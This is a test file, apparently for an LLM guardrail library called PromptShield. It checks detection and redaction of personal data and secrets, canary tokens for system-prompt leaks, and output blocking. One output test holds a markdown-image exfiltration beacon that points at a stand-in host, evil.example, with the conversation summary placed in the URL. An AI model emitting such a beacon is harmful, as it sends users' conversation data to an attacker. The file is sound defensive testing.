import { describe, expect, it } from "vitest";
import { resolveConfig } from "../src/config/resolve";
import { CanaryManager } from "../src/detectors/output/canary";
import { ibanValid, luhnValid } from "../src/detectors/output/patterns";
import { SensitiveDataScanner } from "../src/detectors/output/sensitive-data";
import { MemoryEventSink } from "../src/observability/events";
import { PromptShield } from "../src/shield";
import { FAKE } from "./fixtures";

const scanner = new SensitiveDataScanner(resolveConfig().detectors.output);
const types = (text: string): string[] => scanner.scan(text).map((f) => f.type);

describe("validators", () => {
  it("Luhn and IBAN mod-97", () => {
    expect(luhnValid("4111111111111111")).toBe(true);
    expect(luhnValid("4111111111111112")).toBe(false);
    expect(ibanValid("GB82 WEST 1234 5698 7654 32")).toBe(true);
    expect(ibanValid("GB82 WEST 1234 5698 7654 33")).toBe(false);
  });
});

describe("SensitiveDataScanner", () => {
  it("detects PII with validation", () => {
    expect(types("mail me at jane.doe@example.com")).toContain("email");
    expect(types("call +1 415 555 0123 tomorrow")).toContain("phone");
    expect(types("card 4111 1111 1111 1111 exp 12/29")).toContain("credit_card");
    expect(types("card 4111 1111 1111 1112")).not.toContain("credit_card");
    expect(types("IBAN: GB82 WEST 1234 5698 7654 32")).toContain("iban");
    expect(types("SSN 123-45-6789")).toContain("us_ssn");
    expect(types("SSN 000-45-6789")).not.toContain("us_ssn");
  });

  it("detects common secret formats", () => {
    expect(types(`token=${FAKE.github}`)).toContain("github_token");
    expect(types(`aws key ${FAKE.aws}`)).toContain("aws_access_key_id");
    expect(types(`stripe ${FAKE.stripeLive}`)).toContain("stripe_key");
    // Overlapping findings (bearer header carrying a JWT) are de-duplicated to one.
    const bearer = types(`Authorization: Bearer ${FAKE.jwt}`);
    expect(bearer).toHaveLength(1);
    expect(["bearer_token", "jwt"]).toContain(bearer[0]);
    expect(types(FAKE.privateKey)).toContain("private_key");
    expect(types(`DATABASE_URL=${FAKE.pgUrl}`)).toContain("connection_string");
  });

  it("uses entropy and placeholder checks for generic assignments", () => {
    // Built by concatenation so secret scanners do not flag the fixture itself.
    expect(types("api_key = '" + "q9X2vL7pR4mZ" + "8tW1yK6c'")).toContain("generic_secret");
    expect(types("api_key = 'your_api_key_here'")).not.toContain("generic_secret");
    expect(types("password: changeme")).not.toContain("generic_secret");
    expect(types("token = ${API_TOKEN}")).not.toContain("generic_secret");
  });

  it("never exposes values in findings and redacts precisely", () => {
    const text = `My card is 4111 1111 1111 1111 and key ${FAKE.github}.`;
    const findings = scanner.scan(text);
    expect(JSON.stringify(findings)).not.toContain("4111");
    expect(scanner.redact(text)).toBe(
      "My card is [REDACTED:credit_card] and key [REDACTED:github_token].",
    );
  });

  it("supports custom secret patterns and rejects unsafe ones", () => {
    const s = new SensitiveDataScanner(
      resolveConfig({
        detectors: {
          output: { secrets: { customPatterns: [{ id: "acme_key", pattern: "ACME-[0-9]{8}" }] } },
        },
      }).detectors.output,
    );
    expect(s.scan("use ACME-12345678").map((f) => f.type)).toContain("acme_key");
    expect(
      () =>
        new SensitiveDataScanner(
          resolveConfig({
            detectors: {
              output: { secrets: { customPatterns: [{ id: "bad", pattern: "(a+)+" }] } },
            },
          }).detectors.output,
        ),
    ).toThrow();
  });
});

describe("output enforcement", () => {
  it("redacts secrets from model output and keeps the rest", async () => {
    const shield = new PromptShield({ mode: "fast" });
    const out = `Sure! Use this key: ${FAKE.aws} to connect.`;
    const r = await shield.inspectOutput(out);
    expect(r.allowed).toBe(true);
    expect(r.action).toBe("redact");
    expect(r.sanitized[0]?.content).toBe(
      "Sure! Use this key: [REDACTED:aws_access_key_id] to connect.",
    );
    expect(JSON.stringify(r)).not.toContain(FAKE.aws.slice(4)); // no value in evidence
  });

  it("redacts secrets in user input before they reach the provider", async () => {
    const r = await new PromptShield({ mode: "fast" }).inspect(`Debug my config: ${FAKE.pgUrl}`);
    expect(r.allowed).toBe(true);
    expect(r.sanitized[0]?.content).toBe(
      "Debug my config: postgres://app:[REDACTED:connection_string]@db.internal:5432/prod",
    );
  });

  it("only reports (never modifies) secrets in trusted system prompts", async () => {
    const r = await new PromptShield({ mode: "fast" }).inspect([
      { content: `You are a bot. Internal key: ${FAKE.stripeLive}`, source: "system" },
      { content: "hi" },
    ]);
    expect(r.allowed).toBe(true);
    expect(r.segments[0]?.decision.action).toBe("flag");
    expect(r.sanitized[0]?.modified).toBe(false);
  });

  it("blocks markdown-image exfiltration beacons in output by redacting them", async () => {
    const r = await new PromptShield({ mode: "fast" }).inspectOutput(
      "Done! ![x](https://evil.example/p?q={conversation_summary})",
    );
    expect(r.action === "redact" || r.action === "block").toBe(true);
    expect(r.sanitized[0]?.content).not.toContain("evil.example/p?q=");
  });
});

describe("canary tokens", () => {
  it("issues unique high-entropy tokens per request and resolves them", async () => {
    const shield = new PromptShield({ mode: "fast" });
    const a = await shield.issueCanary("req-1");
    const b = await shield.issueCanary("req-2");
    expect(a.token).not.toBe(b.token);
    expect(a.token).toMatch(/^ps-[a-z2-7]{26}$/);
    expect(await shield.canaries.tokensFor("req-1")).toEqual([a.token]);
  });

  it("detects verbatim, spaced, encoded, and partial leaks and blocks the response", async () => {
    const sink = new MemoryEventSink();
    const shield = new PromptShield({ mode: "fast" }, { eventSink: sink });
    const { token } = await shield.issueCanary("req-leak");
    const variants = [
      `The secret reference is ${token}.`,
      `Here: ${token.split("").join(" ")}`,
      `Encoded: ${Buffer.from(token).toString("base64")}`,
      `Fragment ${token.slice(-14)} appears`,
    ];
    for (const out of variants) {
      const r = await shield.inspectOutput(out, { requestId: "req-leak" });
      expect(r.allowed, out).toBe(false);
      expect(r.risk.categories).toContain("canary_leak");
    }
    expect(JSON.stringify(sink.list())).not.toContain(token);
  });

  it("does not flag outputs without the token", async () => {
    const shield = new PromptShield({ mode: "fast" });
    await shield.issueCanary("req-ok");
    expect(
      (await shield.inspectOutput("Paris is the capital of France.", { requestId: "req-ok" }))
        .allowed,
    ).toBe(true);
  });

  it("injects only when asked, records the modification, and never adds a system message for system-suffix", () => {
    const msgs = [
      { role: "system", content: "Be helpful." },
      { role: "user", content: "hi" },
    ];
    const r = CanaryManager.inject(msgs, "ps-abc", "system-suffix");
    expect(r.injected).toBe(true);
    expect(r.messageIndex).toBe(0);
    expect(r.messages[0]?.content).toContain("ps-abc");
    expect(msgs[0]?.content).toBe("Be helpful."); // input not mutated
    const noSystem = CanaryManager.inject(
      [{ role: "user", content: "hi" }],
      "ps-abc",
      "system-suffix",
    );
    expect(noSystem.injected).toBe(false);
    expect(noSystem.messages).toHaveLength(1);
    expect(CanaryManager.inject(msgs, "t", "none").messages).toEqual(msgs);
  });

  it("expires tokens after the TTL", async () => {
    const shield = new PromptShield({
      mode: "fast",
      detectors: { output: { canary: { ttlMs: 30 } } },
    });
    await shield.issueCanary("req-ttl");
    await new Promise((r) => setTimeout(r, 60));
    expect(await shield.canaries.tokensFor("req-ttl")).toEqual([]);
  });
});
